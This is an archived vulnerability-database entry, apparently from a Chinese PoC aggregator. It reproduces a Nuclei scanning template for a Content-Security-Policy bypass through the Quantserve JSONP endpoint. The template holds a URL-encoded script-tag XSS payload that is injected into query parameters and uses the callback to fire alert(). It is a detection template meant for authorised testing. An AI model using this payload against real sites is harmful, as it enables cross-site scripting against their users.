---
title: 'quantserve-secure-csp-bypass: Content-Security-Policy Bypass - Quantserve Secure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Quantserve Secure
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-secure-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cjE88UtaDWyNfwuH0sz74WCsP2xGR1uRcRrcmdSWMl5kBZXMQdmUvW3eovpju8XFoAgQin2ocQNOVvLYKiYkK9ilXnDniBXqB3FHSdf95QmihD_UYix9Gw
references:
- https://s4e.io/tools/quantserve-secure-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# quantserve-secure-csp-bypass: Content-Security-Policy Bypass - Quantserve Secure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cjE88UtaDWyNfwuH0sz74WCsP2xGR1uRcRrcmdSWMl5kBZXMQdmUvW3eovpju8XFoAgQin2ocQNOVvLYKiYkK9ilXnDniBXqB3FHSdf95QmihD_UYix9Gw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Quantserve Secure
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: quantserve-secure-csp-bypass

info:
  name: Content-Security-Policy Bypass - Quantserve Secure
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,quantserve-secure,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "quantserve.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: quantserve_secure_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://secure.quantserve.com/api/segments.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "quantserve_secure_csp_xss == true"
# digest: 4b0a00483046022100e0c2990607f3f51dd0fe3376135d1c94d17ef69cc85a1163cab711577779c3b9022100fbb7171b25a4f8be6ab37caab8408d4cf8cab566d54a0542cd70f0dfd68ed17c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_quantserve-secure-csp-bypass-content-security-policy-bypass-quantserve-secure.yaml`](../../pocs/2025/2025_quantserve-secure-csp-bypass-content-security-policy-bypass-quantserve-secure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-secure-csp-bypass.yaml
- https://s4e.io/tools/quantserve-secure-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
